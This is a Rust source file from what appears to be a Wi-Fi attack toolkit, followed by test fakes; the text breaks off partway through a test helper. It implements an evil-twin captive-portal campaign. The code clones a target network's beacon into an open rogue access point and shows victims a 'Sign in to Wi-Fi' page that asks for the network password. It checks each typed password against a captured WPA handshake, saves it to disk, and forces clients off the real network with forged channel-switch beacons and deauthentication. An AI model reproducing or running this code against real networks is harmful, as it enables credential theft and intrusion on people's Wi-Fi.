//! PortalCampaign: the open rogue twin that harvests the Wi-Fi password over
//! a captive portal (`campaigns/portal/campaign.py`).
//!
//! EAPHammer-parity campaign (EAPHammer-PARITY Phase 3, issue #55): clone the
//! target's beacon into an OPEN twin under the target's (or a spoofed) BSSID,
//! answer probe/auth/assoc, then run the pure-Rust DHCP/DNS/HTTP data path for
//! every station that associates ([`crate::portal::netstack`]). The captive
//! portal asks for the network password; a typed PSK is verified against the
//! target's captured handshake (MIC recompute via
//! [`wifit3_protocol::wpa_psk::psk_matches`]) and saved to `captures/`. While
//! the portal runs, [`crate::portal::steering::PortalSteering`] migrates the
//! target's clients onto the twin (forged CSA beacon, 802.11v BTM invite,
//! then targeted deauth for stragglers - never a broadcast deauth sweep), and
//! the radio is released the moment a typed password verifies: the harvest is
//! complete.
//!
//! The portal pages are user-owned: [`crate::portal::templates::PortalTemplates`]
//! seeds a template directory on first start and renders the user's
//! `index.html` / `result.html` with the modal's title / message / button text
//! substituted.
//!
//! Typed differences from the baseline (plan §41.9, ADR-0002):
//! - The baseline's beacon task + RX callback + steering poll merge into one
//!   worker-thread loop: [`crate::portal::responder::PortalAp::pump`] drains
//!   the RX queue, [`PortalAp::maybe_beacon`] keeps the 100 TU cadence, and
//!   the steering cadence is deadline-gated inside the same iteration.
//! - `array.select_iface` never gates this campaign (the baseline's modal
//!   pre-elects the card), so `Campaign::channel` stays `None`.
//! - The PSK hook reads the target's handshakes through
//!   [`wifit3_wireless::radio::RadioArray::access_point`] (the live registry
//!   view) instead of a shared mutable `AccessPoint` object; the campaign
//!   therefore holds an `Arc<dyn RadioArray + Send + Sync>`.
//! - `Config.captures_dir` (a process global) becomes an explicit
//!   constructor argument, per the `wifit3-storage` save-path convention.
//! - Multi-card steering rides [`PortalInput::members`]: `RadioArray` has no
//!   `members()`/`supported_channels` surface yet (Phase 6), so the modal
//!   passes the extra cards; the baseline's per-pass `array.lease(channel,
//!   iface)` wrap is dropped (the campaign thread owns the card during the
//!   blocking punt, exactly as it owned the host card).
//! - A PSK save failure is logged and the capture still booked (the baseline
//!   would raise through the responder; booking preserves the harvest).

use std::collections::BTreeSet;
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use wifit3_crypto::hc22000_format::parse_hc22000;
use wifit3_protocol::mac::{mac_to_str, str_to_mac};
use wifit3_protocol::wpa::is_valid_psk;
use wifit3_protocol::wpa_psk::psk_matches;
use wifit3_storage::save::fresh_path;
use wifit3_types::dot11::SAE_AKM_SUITES;
use wifit3_types::models::handshake_crack::{PSK_CAPTURE_AKMS, crackable_pairs, hc22000_line};
use wifit3_types::models::{AccessPoint, EapolHandshake};
use wifit3_types::newtypes::{Channel, MacAddress};
use wifit3_wireless::radio::{RadioArray, RadioInterface};

use crate::campaign::{Campaign, CampaignContext};
use crate::portal::responder::{PortalAp, PortalApOptions, PskFn, open_beacon_clone};
use crate::portal::steering::PortalSteering;
use crate::portal::templates::{PortalTemplates, default_portal_dir, seed_portal_dir};

/// The baseline's `DEFAULT_PORTAL_TITLE`.
pub const DEFAULT_PORTAL_TITLE: &str = "Sign in to Wi-Fi";
/// The baseline's `DEFAULT_PORTAL_MESSAGE`.
pub const DEFAULT_PORTAL_MESSAGE: &str = "Enter the Wi-Fi password to continue.";
/// The baseline's `DEFAULT_PORTAL_BUTTON_TEXT`.
pub const DEFAULT_PORTAL_BUTTON_TEXT: &str = "Connect";

/// Live handshake lookup for the PSK hook: the registry view of the target.
pub type HandshakeLookup = Arc<dyn Fn([u8; 6]) -> Option<EapolHandshake> + Send + Sync>;

/// Judge a typed PSK against the target's captured handshake for one client.
///
/// True when the PSK reproduces a crackable pair's M2 MIC, False when a pair
/// exists but the PSK does not match it, None when there is no crackable
/// handshake to judge against (a new device, or no 4-way captured yet).
/// Reuses the exact hashcat path (`hc22000_line` -> `psk_matches`), so the
/// verdict is the same one a cracker would reach.
pub fn verify_psk(psk: &str, hs: Option<&EapolHandshake>, ssid_bytes: &[u8]) -> Option<bool> {
    let hs = hs?;
    let pairs = crackable_pairs(hs);
    if pairs.is_empty() {
        return None;
    }
    for pair in &pairs {
        let line = hc22000_line(ssid_bytes, hs, pair);
        if let Some(parsed) = parse_hc22000(&line) {
            if psk_matches(psk, &parsed) {
                return Some(true);
            }
        }
    }
    Some(false)
}

/// Write one portal-captured PSK file under `captures/`. Always a new file: a
/// repeat submission of the same client is a new event, not a dedupe hit.
pub fn save_portal_psk(
    captures_dir: &Path,
    ssid: Option<&str>,
    bssid: &str,
    client_mac: &str,
    psk: &str,
    verified: Option<bool>,
) -> std::io::Result<PathBuf> {
    fs::create_dir_all(captures_dir)?;
    let path = fresh_path(captures_dir, ssid, bssid, "_portal_psk.txt", None);
    let verdict = match verified {
        Some(true) => "verified against captured handshake",
        Some(false) => "does NOT match captured handshake",
        None => "unverified (no crackable handshake captured)",
    };
    let content = format!(
        "SSID:  {}\nBSSID: {}\nClient: {}\nPSK:   {}\nState: {}\n",
        ssid.unwrap_or("<hidden>"),
        bssid,
        client_mac,
        psk,
        verdict
    );
    fs::write(&path, content)?;
    Ok(path)
}

/// A second card the modal made available for steering on another channel
/// (the baseline reads `array.members` + `supported_channels`; `RadioArray`
/// has no members() surface yet, so the cards ride the input).
pub struct SteerCard {
    /// The card itself.
    pub iface: Box<dyn RadioInterface + Send>,
    /// The channels this card can reach.
    pub supported_channels: Vec<Channel>,
}

/// The modal's output: which interface hosts the twin, where, and the
/// portal's text.
pub struct PortalInput {
    /// The card that hosts the twin (the baseline's `host_iface`).
    pub host_iface: Box<dyn RadioInterface + Send>,
    /// The channel the twin beaconing runs on.
    pub host_channel: Channel,
    /// The twin's BSSID; equal to the target's mirrors it.
    pub host_bssid: String,
    /// The portal page title.
    pub title: String,
    /// The portal page message.
    pub message: String,
    /// The portal form button text.
    pub button_text: String,
    /// Where a verified client is sent after capture.
    pub redirect_url: String,
    /// Template directory; empty → the platform default.
    pub portal_dir: String,
    /// Extra cards available for steering on other channels.
    pub members: Vec<SteerCard>,
}

impl PortalInput {
    /// The baseline dataclass shape: iface + channel + BSSID, default text.
    pub fn new(
        host_iface: Box<dyn RadioInterface + Send>,
        host_channel: Channel,
        host_bssid: &str,
    ) -> Self {
        Self {
            host_iface,
            host_channel,
            host_bssid: host_bssid.to_string(),
            title: DEFAULT_PORTAL_TITLE.to_string(),
            message: DEFAULT_PORTAL_MESSAGE.to_string(),
            button_text: DEFAULT_PORTAL_BUTTON_TEXT.to_string(),
            redirect_url: String::new(),
            portal_dir: String::new(),
            members: Vec::new(),
        }
    }
}

/// What the PSK hook has harvested; shared with the responder's hook closure
/// behind an `Arc<Mutex<>>` (the baseline mutates campaign fields directly).
#[derive(Clone, Default)]
pub struct PortalHarvest {
    /// At least one password was submitted.
    pub captured: bool,
    /// `(client_mac, psk, verdict)` per submission, in order.
    pub captured_psks: Vec<(String, String, Option<bool>)>,
    /// One saved capture file per submission.
    pub saved_paths: Vec<PathBuf>,
    /// A typed password verified against the captured handshake: the
    /// campaign's own end condition.
    pub psk_verified: bool,
}

/// The portal campaign. See the module docs for the typed differences.
pub struct PortalCampaign {
    array: Arc<dyn RadioArray + Send + Sync>,
    ap: AccessPoint,
    ssid_bytes: Vec<u8>,
    target_channel: Channel,
    host_channel: Channel,
    host_bssid: [u8; 6],
    host_bssid_str: String,
    redirect_url: String,
    same_bssid: bool,
    twin_beacon: Vec<u8>,
    templates: PortalTemplates,
    responder: Option<PortalAp>,
    harvest: Arc<Mutex<PortalHarvest>>,
    psk_handler: PskFn,
    steering: PortalSteering,
    steer_no_iface_logged: bool,
    host_iface: Box<dyn RadioInterface + Send>,
    members: Vec<SteerCard>,
}

impl PortalCampaign {
    /// The baseline's `__init__`: refuses a beaconless or hidden target.
    pub fn new(
        array: Arc<dyn RadioArray + Send + Sync>,
        ap: AccessPoint,
        input: PortalInput,
        captures_dir: impl Into<PathBuf>,
    ) -> Result<Self, String> {
        let beacon = ap
            .last_beacon_frame
            .as_ref()
            .ok_or("Portal needs a captured beacon to clone; none seen yet.")?;
        let ssid = ap
            .ssid
            .as_deref()
            .filter(|ssid| !ssid.is_empty())
            .ok_or("Portal needs a known SSID: target is hidden.")?;
        let PortalInput {
            host_iface,
            host_channel,
            host_bssid,
            title,
            message,
            button_text,
            redirect_url,
            portal_dir,
            members,
        } = input;
        let host_bssid = str_to_mac(&host_bssid).map_err(|error| error.to_string())?;
        let same_bssid = host_bssid == *ap.bssid.as_bytes();
        let twin_beacon = open_beacon_clone(
            beacon,
            i32::from(host_channel.get()),
            if same_bssid { None } else { Some(&host_bssid) },
        )
        .map_err(|error| error.to_string())?;
        let captures_dir = captures_dir.into();
        let portal_dir =
            if portal_dir.is_empty() { default_portal_dir() } else { expand_user(&portal_dir) };
        let templates = PortalTemplates::new(portal_dir)
            .with_text(&title, &message, &button_text)
            .with_ssid(ssid);
        let steering = PortalSteering::new(
            *ap.bssid.as_bytes(),
            host_bssid,
            host_channel.get(),
            ap.channel.get(),
            Some(beacon),
            ap.pmf_posture(),
        );
        let host_bssid_str = mac_to_str(&host_bssid);
        let ssid_bytes =
            ap.ssid_bytes.as_ref().map(|bytes| bytes.as_bytes().to_vec()).unwrap_or_default();
        let harvest = Arc::new(Mutex::new(PortalHarvest::default()));
        // The PSK hook (the baseline's `_check_psk`): validate, verify against
        // the target's live captured handshake, save. Runs on the campaign
        // thread inside the responder's data path.
        let lookup: HandshakeLookup = {
            let array = Arc::clone(&array);
            let bssid_str = ap.bssid.to_string();
            Arc::new(move |mac: [u8; 6]| {
                array
                    .access_point(&bssid_str)
                    .and_then(|live| live.handshakes.get(&MacAddress::new(mac)).cloned())
            })
        };
        let psk_handler: PskFn = {
            let harvest = Arc::clone(&harvest);
            let lookup = Arc::clone(&lookup);
            let ssid_bytes = ssid_bytes.clone();
            let captures_dir = captures_dir.clone();
            let ap_ssid = ap.ssid.clone();
            let bssid_str = ap.bssid.to_string();
            Arc::new(move |mac, psk| {
                if !is_valid_psk(psk) || psk.contains(['\r', '\n', '\0']) {
                    tracing::info!("portal: rejected malformed PSK from {}", mac_to_str(&mac));
                    return None;
                }
                let hs = lookup(mac);
                let verdict = verify_psk(psk, hs.as_ref(), &ssid_bytes);
                let path = save_portal_psk(
                    &captures_dir,
                    ap_ssid.as_deref(),
                    &bssid_str,
                    &mac_to_str(&mac),
                    psk,
                    verdict,
                );
                let mut harvest = harvest.lock().unwrap_or_else(|poisoned| poisoned.into_inner());
                match path {
                    Ok(path) => harvest.saved_paths.push(path),
                    Err(error) => {
                        tracing::error!("portal: saving the captured PSK failed: {error}");
                    }
                }
                harvest.captured_psks.push((mac_to_str(&mac), psk.to_string(), verdict));
                harvest.captured = true;
                if verdict == Some(true) {
                    harvest.psk_verified = true;
                }
                tracing::info!("portal: captured PSK from {}", mac_to_str(&mac));
                verdict
            })
        };
        let target_channel = ap.channel;
        Ok(Self {
            array,
            ap,
            ssid_bytes,
            target_channel,
            host_channel,
            host_bssid,
            host_bssid_str,
            redirect_url,
            same_bssid,
            twin_beacon,
            templates,
            responder: None,
            harvest,
            psk_handler,
            steering,
            steer_no_iface_logged: false,
            host_iface,
            members,
        })
    }

    /// The baseline's `_check_psk` entry: validate, verify, save, book.
    pub fn check_psk(&self, client_mac: &str, psk: &str) -> Option<bool> {
        let Ok(mac) = str_to_mac(client_mac) else {
            return None;
        };
        (self.psk_handler)(mac, psk)
    }

    /// A snapshot of what the PSK hook has harvested.
    pub fn harvest_snapshot(&self) -> PortalHarvest {
        self.harvest.lock().unwrap_or_else(|poisoned| poisoned.into_inner()).clone()
    }

    /// The responder, once [`Campaign::loop_body`] brought it up.
    pub fn responder(&self) -> Option<&PortalAp> {
        self.responder.as_ref()
    }

    /// Whether a typed password verified: the campaign's own end condition
    /// (the baseline's `check_auto_stop`).
    pub fn psk_verified(&self) -> bool {
        self.harvest.lock().unwrap_or_else(|poisoned| poisoned.into_inner()).psk_verified
    }

    // ----- client steering (move the target's clients onto the twin) ------------

    /// MACs still associated to the real target: the STAs a steering pass
    /// moves. Stations that actually joined the twin (a DHCP lease from its
    /// netstack) are excluded: on a same-BSSID twin the sink cannot tell them
    /// apart from real-AP clients (one BSSID, one registry entry), so without
    /// this the ladder re-kicks a client that already sits on the twin every
    /// pass (the M3 pile-up). Only plaintext DHCP proves the station is ours.
    fn target_clients(&self) -> Vec<[u8; 6]> {
        let clients = self.array.clients();
        if clients.is_empty() {
            return Vec::new();
        }
        let target = self.ap.bssid.to_string().to_lowercase();
        let own: BTreeSet<String> = self.array.forged_macs().into_iter().collect();
        let on_twin: BTreeSet<String> =
            self.responder.as_ref().map(|responder| responder.leased_clients()).unwrap_or_default();
        clients
            .iter()
            .filter(|(mac, client)| {
                let parked = client
                    .bssid
                    .as_ref()
                    .is_some_and(|bssid| bssid.to_string().to_lowercase() == target);
                parked && !own.contains(mac) && !on_twin.contains(mac)
            })
            .filter_map(|(mac, _)| str_to_mac(mac).ok())
            .collect()
    }

    /// One steering cadence: invite (CSA/BTM) first, targeted deauth for the
    /// stragglers. The card that can TX on the target channel: the host when
    /// it already sits there, else a member supporting the channel.
    fn steer_pass(&mut self) {
        if !self.steering.active() {
            return;
        }
        let clients = self.target_clients();
        if clients.is_empty() || !self.steering.due(Instant::now()) {
            return;
        }
        if self.host_iface.current_channel() == self.target_channel {
            self.steering.punt(&mut *self.host_iface, &clients);
            return;
        }
        let card = self
            .members
            .iter()
            .position(|member| member.supported_channels.contains(&self.target_channel));
        match card {
            Some(index) => {
                let member = &mut self.members[index];
                self.steering.punt(&mut *member.iface, &clients);
            }
            None => {
                if !self.steer_no_iface_logged {
                    self.steer_no_iface_logged = true;
                    tracing::info!("portal: no card on the target channel; client steering idle");
                }
            }
        }
    }
}

impl Campaign for PortalCampaign {
    fn key(&self) -> &'static str {
        "portal"
    }
    fn button_id(&self) -> Option<&'static str> {
        Some("btn-portal")
    }
    fn idle_label(&self) -> &'static str {
        "Portal"
    }
    fn run_label(&self) -> &'static str {
        "Stop Portal"
    }
    fn idle_variant(&self) -> &'static str {
        "primary"
    }
    fn run_variant(&self) -> &'static str {
        "error"
    }

    fn visible(ap: &AccessPoint) -> bool {
        ap.ssid.as_deref().is_some_and(|ssid| !ssid.is_empty()) && !ap.akm_suites.is_empty()
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String> {
        let psk_or_sae = PSK_CAPTURE_AKMS
            .iter()
            .chain(SAE_AKM_SUITES.iter())
            .any(|akm| ap.akm_suites.contains(akm));
        if !psk_or_sae {
            return Some("Needs a PSK or SAE network".to_string());
        }
        if !ap.rsn_valid {
            return Some("Needs a WPA2/WPA3 network".to_string());
        }
        if ap.last_beacon_frame.is_none() {
            return Some("no beacon captured yet".to_string());
        }
        None
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        // Bring the twin up first: the fake AP starts beaconing immediately.
        // Template seeding is filesystem work and the renderer falls back to
        // the built-in defaults if a page is requested before the files exist,
        // so it never delays the captive portal.
        let responder = PortalAp::new(
            self.host_bssid,
            self.ssid_bytes.clone(),
            self.host_channel,
            self.twin_beacon.clone(),
            PortalApOptions {
                on_psk: Some(Arc::clone(&self.psk_handler)),
                templates: Some(self.templates.clone()),
                redirect_url: self.redirect_url.clone(),
                stray_deauth: !self.same_bssid,
                ..PortalApOptions::new()
            },
        );
        self.responder = Some(responder);
        {
            let host: &mut dyn RadioInterface = &mut *self.host_iface;
            self.responder
                .as_mut()
                .ok_or("responder missing")?
                .start(host)
                .map_err(|error| error.to_string())?;
        }
        if self.same_bssid {
            self.array.ignore_stray_beacons(&self.host_bssid_str, self.host_channel);
        } else {
            self.array.mark_evil_twin(&self.host_bssid_str);
            self.array.record_injected_beacon(
                &self.twin_beacon,
                self.host_iface.name(),
                self.host_channel,
            );
        }
        for path in seed_portal_dir(&self.templates.directory) {
            tracing::info!("portal: seeded default template {}", path.display());
        }

        while !cx.stopped() {
            // RX pump + beacon cadence on this one worker thread (typed
            // difference: the baseline's beacon task + RX callback merge
            // here). The pump timeout is the time left on the beacon
            // deadline, so the twin keeps its 100 TU cadence and a stop
            // lands within one period.
            {
                let Some(responder) = self.responder.as_mut() else { break };
                let timeout = responder.beacon_wait(Instant::now()).max(Duration::from_millis(1));
                let host: &mut dyn RadioInterface = &mut *self.host_iface;
                responder.pump(host, timeout);
                responder.maybe_beacon(host, Instant::now());
            }
            self.steer_pass();
            if self.psk_verified() {
                // The typed password verified against the captured handshake:
                // the portal's whole job is done, so release the radio
                // instead of waiting for the user.
                tracing::info!("portal: verified password captured; releasing the radio");
                break;
            }
        }
        Ok(())
    }

    fn teardown(&mut self) -> Result<(), String> {
        // Best-effort throughout (the baseline's try/except ladder): a card
        // that vanished mid-campaign must not skip the remaining cleanup.
        let Some(responder) = self.responder.as_mut() else {
            return Ok(());
        };
        let host: &mut dyn RadioInterface = &mut *self.host_iface;
        responder.stop(host);
        if self.same_bssid {
            self.array.stop_ignoring_stray_beacons(&self.host_bssid_str);
        }
        if let Err(error) = host.set_channel(self.target_channel) {
            tracing::error!(
                "portal: restoring channel {} failed: {error}",
                self.target_channel.get()
            );
        }
        Ok(())
    }

    fn check_auto_stop(&mut self) -> bool {
        self.psk_verified()
    }
}

/// The baseline's `Path.expanduser()`: `~` / `~/...` under `$HOME`.
fn expand_user(path: &str) -> PathBuf {
    match path.strip_prefix('~') {
        Some(rest) => {
            let home = std::env::var("HOME").unwrap_or_default();
            PathBuf::from(home).join(rest.trim_start_matches('/'))
        }
        None => PathBuf::from(path),
    }
}
#[cfg(test)]
mod tests {
    use super::*;
    use crate::portal::netstack::{ip::build_ipv4, udp::build_udp};
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::thread::JoinHandle;
    use wifit3_protocol::auth_assoc::{assoc_req, auth_req};
    use wifit3_protocol::eapol::{data_header, eapol_key, set_mic};
    use wifit3_protocol::ie::{ds_param_ie, generic_rsn_ie, ssid_ie};
    use wifit3_protocol::mac::BROADCAST_MAC;
    use wifit3_protocol::parser::WlanFrameParser;
    use wifit3_protocol::wpa_psk::mic_for;
    use wifit3_types::dot11::{AKM_PSK, AKM_SAE};
    use wifit3_types::models::Client;
    use wifit3_types::newtypes::{Bssid, SsidBytes};
    use wifit3_wireless::radio::{LeaseSpec, RadioLease, RxCallback};

    const BSSID: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78];
    const BSSID_STR: &str = "94:83:c4:8c:3f:78";
    const BSSID_OTHER: [u8; 6] = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x79];
    const CLIENT: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    const CLIENT_STR: &str = "02:aa:bb:cc:dd:ee";
    const CLIENT2: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0x02];
    const CLIENT2_STR: &str = "02:aa:bb:cc:dd:02";
    const SSID: &str = "GL-Test";
    const PSK: &str = "ThisIsAPassword";

    fn beacon() -> Vec<u8> {
        let mut out = vec![0x80, 0x00, 0x00, 0x00];
        out.extend_from_slice(&BROADCAST_MAC);
        out.extend_from_slice(&BSSID);
        out.extend_from_slice(&BSSID);
        out.extend_from_slice(&[0x00, 0x00]); // sequence
        out.extend_from_slice(&0u64.to_le_bytes()); // timestamp
        out.extend_from_slice(&100u16.to_le_bytes()); // beacon interval
        out.extend_from_slice(&0x0411u16.to_le_bytes()); // ESS + privacy + short slot
        out.extend_from_slice(&ssid_ie(SSID.as_bytes()));
        out.extend_from_slice(&wifit3_protocol::ie::rates_ie(11));
        out.extend_from_slice(&ds_param_ie(11));
        out.extend_from_slice(&generic_rsn_ie());
        out
    }

    fn target(
        beacon: Option<Vec<u8>>,
        ssid: Option<&str>,
        akm_suites: Vec<u8>,
        rsn_valid: bool,
    ) -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::new(BSSID));
        ap.ssid = ssid.map(str::to_string);
        ap.ssid_bytes = ssid.map(|s| SsidBytes::new(s.as_bytes()));
        ap.channel = Channel::new(11);
        ap.last_beacon_frame = beacon;
        ap.akm_suites = akm_suites;
        ap.rsn_valid = rsn_valid;
        ap
    }

    fn full_target() -> AccessPoint {
        target(Some(beacon()), Some(SSID), vec![AKM_PSK], true)
    }

    /// One M1/M2 pair whose M2 MIC the given PSK reproduces (the exact
    /// hashcat path; the baseline's `_crackable_hs`).
    fn crackable_hs(psk: &str) -> EapolHandshake {
        let anonce: Vec<u8> = (0..32u8).collect();
        let snonce: Vec<u8> = (64..96u8).collect();
        let rsn_ie_kd: Vec<u8> = (0..22)
            .map(|i| {
                let text = "30140100000fac040100000fac040100000fac020000";
                u8::from_str_radix(&text[i * 2..i * 2 + 2], 16).expect("hex")
            })
            .collect();
        let m2_zeroed =
            eapol_key(0x010A, 0, 1, &snonce, &rsn_ie_kd, &[0u8; 16]).expect("m2 zeroed");
        let mic = mic_for(psk, SSID.as_bytes(), &BSSID, &CLIENT, &anonce, &snonce, &m2_zeroed);
        let m2 = set_mic(&m2_zeroed, &mic).expect("m2");
        let mut hs = EapolHandshake::new(Bssid::new(BSSID), MacAddress::new(CLIENT));
        hs.beacon_frame = Some(beacon());
        hs.akm_offered = vec![AKM_PSK];
        hs.messages.push(wifit3_types::models::HandshakeMessage {
            raw: Vec::new(),
            msg_num: 1,
            replay_hex: "0000000000000001".to_string(),
            nonce: anonce.clone(),
            mic: vec![0u8; 16],
            eapol_payload: eapol_key(0x008A, 16, 1, &anonce, &[], &[0u8; 16]).expect("m1"),
            timestamp: 1.0,
            akm: Some(AKM_PSK),
            akm_selection_rejected: false,
            mdid: Vec::new(),
            r0khid: Vec::new(),
            r1khid: Vec::new(),
        });
        hs.messages.push(wifit3_types::models::HandshakeMessage {
            raw: Vec::new(),
            msg_num: 2,
            replay_hex: "0000000000000001".to_string(),
            nonce: snonce,
            mic,
            eapol_payload: m2,
            timestamp: 1.1,
            akm: Some(AKM_PSK),
            akm_selection_rejected: false,
            mdid: Vec::new(),
            r0khid: Vec::new(),
            r1khid: Vec::new(),
        });
        hs
    }

    // ----- fakes -----------------------------------------------------------------

    /// A recording interface: frames land here; error flags kill the card.
    #[derive(Clone, Default)]
    struct SimIface {
        sent: Arc<Mutex<Vec<Vec<u8>>>>,
        channel: Arc<Mutex<u8>>,
        channel_calls: Arc<Mutex<Vec<u8>>>,
        fake_mac_clears: Arc<Mutex<usize>>,
        subs: Arc<Mutex<Vec<RxCallback>>>,
        clear_fails: Arc<AtomicBool>,
        set_channel_fails: Arc<AtomicBool>,
        fake_mac_returns: bool,
    }

    impl SimIface {
        fn new(channel: u8) -> Self {
            Self {
                channel: Arc::new(Mutex::new(channel)),
                clear_fails: Arc::new(AtomicBool::new(false)),
                set_channel_fails: Arc::new(AtomicBool::new(false)),
                fake_mac_returns: true,
                ..Self::default()
            }
        }
        fn sent(&self) -> Vec<Vec<u8>> {
            self.sent.lock().unwrap().clone()
        }
        fn current_channel(&self) -> u8 {
            *self.channel.lock().unwrap()
        }
        fn fake_mac_clears(&self) -> usize {
            *self.fake_mac_clears.lock().unwrap()
        }
    }

    impl RadioInterface for SimIface {
        fn name(&self) -> &str {
            "card0"
        }
        fn current_channel(&self) -> Channel {
            Channel::new(*self.channel.lock().unwrap())
        }
        fn set_channel(&mut self, channel: Channel) -> std::io::Result<()> {
            self.channel_calls.lock().unwrap().push(channel.get());
            if self.set_channel_fails.load(Ordering::SeqCst) {
                return Err(std::io::Error::other("device removed"));
            }
            *self.channel.lock().unwrap() = channel.get();
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> std::io::Result<()> {
            self.sent.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> std::io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> std::io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, callback: RxCallback) -> u64 {
            let mut subs = self.subs.lock().unwrap();
            subs.push(callback);
            subs.len() as u64
        }
        fn unregister_rx_callback(&mut self, id: u64) {
            let mut subs = self.subs.lock().unwrap();
            if (id as usize) <= subs.len() {
                subs.remove(id as usize - 1);
            }
        }
        fn set_fake_mac(
            &mut self,
            mac: [u8; 6],
            _bssid: Option<[u8; 6]>,
        ) -> std::io::Result<Option<String>> {
            if self.fake_mac_returns {
                Ok(Some(wifit3_protocol::mac::mac_to_str(&mac)))
            } else {
                Ok(None)
            }
        }
        fn clear_fake_mac(&mut self) -> std::io::Result<()> {
            *self.fake_mac_clears.lock().unwrap() += 1;
            if self.clear_fails.load(Ordering::SeqCst) {
                return Err(std::io::Error::other("device removed"));
            }
            Ok(())
        }
    }

    struct FakeLease(SimIface);

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.0
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            None
        }
        fn set_random_mac(&mut self) -> std::io::Result<[u8; 6]> {
            Err(std::io::Error::other("no active monitor"))
        }
    }

    /// The recording array: the baseline's `_FakeArray` bookkeeping sets plus
    /// the client registry the steering pass reads.
    #[derive(Clone)]
    struct FakeArray {
        ap: Arc<Mutex<AccessPoint>>,
        clients: Arc<Mutex<Vec<(String, Client)>>>,
        injected_beacons: Arc<Mutex<Vec<Vec<u8>>>>,
        stray_beacons: Arc<Mutex<Vec<(String, Channel)>>>,
        evil_twins: Arc<Mutex<Vec<String>>>,
        unignored: Arc<Mutex<Vec<String>>>,
        iface: SimIface,
    }

    impl FakeArray {
        fn new(ap: AccessPoint, clients: Vec<(String, Client)>) -> Self {
            Self {
                ap: Arc::new(Mutex::new(ap)),
                clients: Arc::new(Mutex::new(clients)),
                injected_beacons: Arc::new(Mutex::new(Vec::new())),
                stray_beacons: Arc::new(Mutex::new(Vec::new())),
                evil_twins: Arc::new(Mutex::new(Vec::new())),
                unignored: Arc::new(Mutex::new(Vec::new())),
                iface: SimIface::new(1),
            }
        }
        fn injected_beacons(&self) -> Vec<Vec<u8>> {
            self.injected_beacons.lock().unwrap().clone()
        }
        fn stray_beacons(&self) -> Vec<(String, Channel)> {
            self.stray_beacons.lock().unwrap().clone()
        }
        fn evil_twins(&self) -> Vec<String> {
            self.evil_twins.lock().unwrap().clone()
        }
        fn unignored(&self) -> Vec<String> {
            self.unignored.lock().unwrap().clone()
        }
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            timeout: Duration,
            poll: Duration,
        ) -> bool {
            let deadline = Instant::now() + timeout;
            loop {
                if condition() {
                    return true;
                }
                if Instant::now() >= deadline {
                    return false;
                }
                std::thread::sleep(poll.min(Duration::from_millis(5)));
            }
        }
        fn lease(&self, _spec: LeaseSpec) -> std::io::Result<Box<dyn RadioLease + Send>> {
            // The portal campaign drives the modal's card directly; it never
            // leases (typed difference: the baseline's per-pass lease wrap).
            Ok(Box::new(FakeLease(self.iface.clone())))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            let ap = self.ap.lock().unwrap();
            (ap.bssid.to_string().to_lowercase() == bssid.to_lowercase()).then(|| ap.clone())
        }
        fn clients(&self) -> Vec<(String, Client)> {
            self.clients.lock().unwrap().clone()
        }
        fn forged_macs(&self) -> Vec<String> {
            Vec::new()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
        fn record_injected_beacon(&self, frame: &[u8], _card_id: &str, _channel_hint: Channel) {
            self.injected_beacons.lock().unwrap().push(frame.to_vec());
        }
        fn ignore_stray_beacons(&self, bssid: &str, channel: Channel) {
            self.stray_beacons.lock().unwrap().push((bssid.to_string(), channel));
        }
        fn stop_ignoring_stray_beacons(&self, bssid: &str) {
            let mut ignored = self.stray_beacons.lock().unwrap();
            ignored.retain(|(mac, _)| mac != bssid);
            drop(ignored);
            self.unignored.lock().unwrap().push(bssid.to_string());
        }
        fn mark_evil_twin(&self, bssid: &str) {
            self.evil_twins.lock().unwrap().push(bssid.to_string());
        }
    }

    fn temp_dir(tag: &str) -> PathBuf {
        static COUNTER: AtomicUsize = AtomicUsize::new(0);
        let dir = std::env::temp_dir().join(format!(
            "wifit3-portal-{tag}-{}-{}",
            std::process::id(),
            COUNTER.fetch_add(1, Ordering::SeqCst)
        ));
        let _ = fs::create_dir_all(&dir);
        dir
    }

    fn input(iface: SimIface, channel: u8, bssid: &str, portal_dir: &Path) -> PortalInput {
        let mut input = PortalInput::new(Box::new(iface), Channel::new(channel), bssid);
        input.portal_dir = portal_dir.display().to_string();
        input
    }

    fn campaign(
        ap: AccessPoint,
        array: FakeArray,
        input: PortalInput,
        dir: &Path,
    ) -> PortalCampaign {
        PortalCampaign::new(Arc::new(array), ap, input, dir.join("captures"))
            .expect("campaign constructs")
    }

    fn wait_for(mut predicate: impl FnMut() -> bool, timeout: Duration) -> bool {
        let deadline = Instant::now() + timeout;
        while !predicate() {
            if Instant::now() >= deadline {
                return false;
            }
            std::thread::sleep(Duration::from_millis(5));
        }
        true
    }

    /// Run `loop_body` + `teardown` on a worker thread (the driver's shape);
    /// returns the stop signal, the completion flag and the join handle that
    /// hands the campaign back for post-loop assertions.
    fn spawn_loop(
        campaign: PortalCampaign,
    ) -> (Arc<AtomicBool>, Arc<AtomicBool>, JoinHandle<PortalCampaign>) {
